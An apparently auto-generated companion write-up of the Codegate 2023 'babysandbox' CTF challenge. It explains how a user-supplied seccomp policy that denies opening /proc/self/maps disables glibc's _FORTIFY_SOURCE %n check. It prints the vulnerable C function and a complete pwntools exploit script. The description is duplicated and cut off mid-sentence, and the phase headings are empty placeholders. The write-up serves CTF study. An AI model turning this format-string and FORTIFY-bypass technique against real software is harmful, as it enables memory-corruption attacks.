# babysandbox - pwnable challenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DC3AFCAF09113DCC`
> Repository: pwning/public-writeup
> Original path: codegate2023/babysandbox/README.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2023/babysandbox/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Codegate 2023
**Difficulty:** 

## Description

We are given an C++ x86\_64 Linux binary (with no PIE, but with _FORTIFY_SOURCE mitagations) along with its source code. The program reads in and installs a seccomp policy from the user, then runs the following function containing a format string bug: The format string bug is straightforward, but the one issue is that _FORTIFY_SOURCE does not allow respect the %n format specifier if the format string lives in writable memory. The goal of the challenge is to devise a seccomp policy that disables the _FORTIFY_SOURCE mitigation. Looking at how glibc detects writable memory, we see that it relies on opening and reading /proc/self/maps. We note that this function fails open (i.e. behaves as if the memory is read-only) if opening /proc/self/maps fails with ENOENT or EACCES. We can arrange for this to happen by providing a seccomp policy which only allows the open() call in read_flag() and fail

## Concept

We are given an C++ x86\_64 Linux binary (with no PIE, but with _FORTIFY_SOURCE mitagations) along with its source code. The program reads in and installs a seccomp policy from the user, then runs the following function containing a format string bug: The format string bug is straightforward, but the one issue is that _FORTIFY_SOURCE does not allow respect the %n format specifier if the format string lives in writable memory. The goal of the challenge is to devise a seccomp policy that disables the _FORTIFY_SOURCE mitigation. Looking at how glibc detects writable memory, we see that it relies on opening and reading /proc/self/maps. We note that this function fails open (i.e. behaves as if the memory is read-only) if opening /proc/self/maps fails with ENOENT or EACCES. We can arrange for this to happen by providing a seccomp policy which only allows the open() call in read_flag() and fail

## Objective

Reproduce the documented solution for babysandbox - pwnable challenge and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

python, pwntools, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```c
void vuln() {
    char input[0x100];
    memset(input, 0, sizeof(input));

    __printf_chk(1, "Let's check our mitigation ^_^\n");
    __printf_chk(1, "Protect : %p\n", &target);
    int res = read(0, input, sizeof(input) - 1);
    if (res < 0) {
        __printf_chk(1, "Functionality is broken T_T\n");
        return;
    }
    // We have a dangerous vulnerability here!
    __printf_chk(1, input);

    if (target == 0x1337) {
        __printf_chk(1, "Mitigation failed.. The flag has been exposed T_T\n");
        read_flag();
    }
    else {
        __printf_chk(1, "\nNow we are safe from memory corruption! Thank you ^_^\n");
    }
    return;
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```py
#!/usr/bin/env python3
from pwn import *
context.update(arch='amd64', os='linux')
p, u = pack, unpack

# gem install seccomp-tools
policy = b'''
A = sys_number
A == openat ? next : ok
A = args[1]
A == 0x402147 ? ok : next
return ERRNO(13)
ok:
return ALLOW
'''

compiled_policy = subprocess.Popen(['seccomp-tools', 'asm', '-', '-f', 'raw'], stdin=subprocess.PIPE, stdout=subprocess.PIPE).communicate(policy)[0]

payload = b''
payload += p32(len(compiled_policy))
payload += compiled_policy

target = 0x404088

fmt = ''
fmt += '%08x' * 13
fmt += f'%{0x1337-13*8}x'
fmt += '%hn'
fmt = fmt.ljust(64).encode()
fmt += p(target)

payload += fmt

open('payload', 'wb').write(payload)
```

## Source

- Repository: `pwning/public-writeup`
- Path: `codegate2023/babysandbox/README.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2023/babysandbox/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
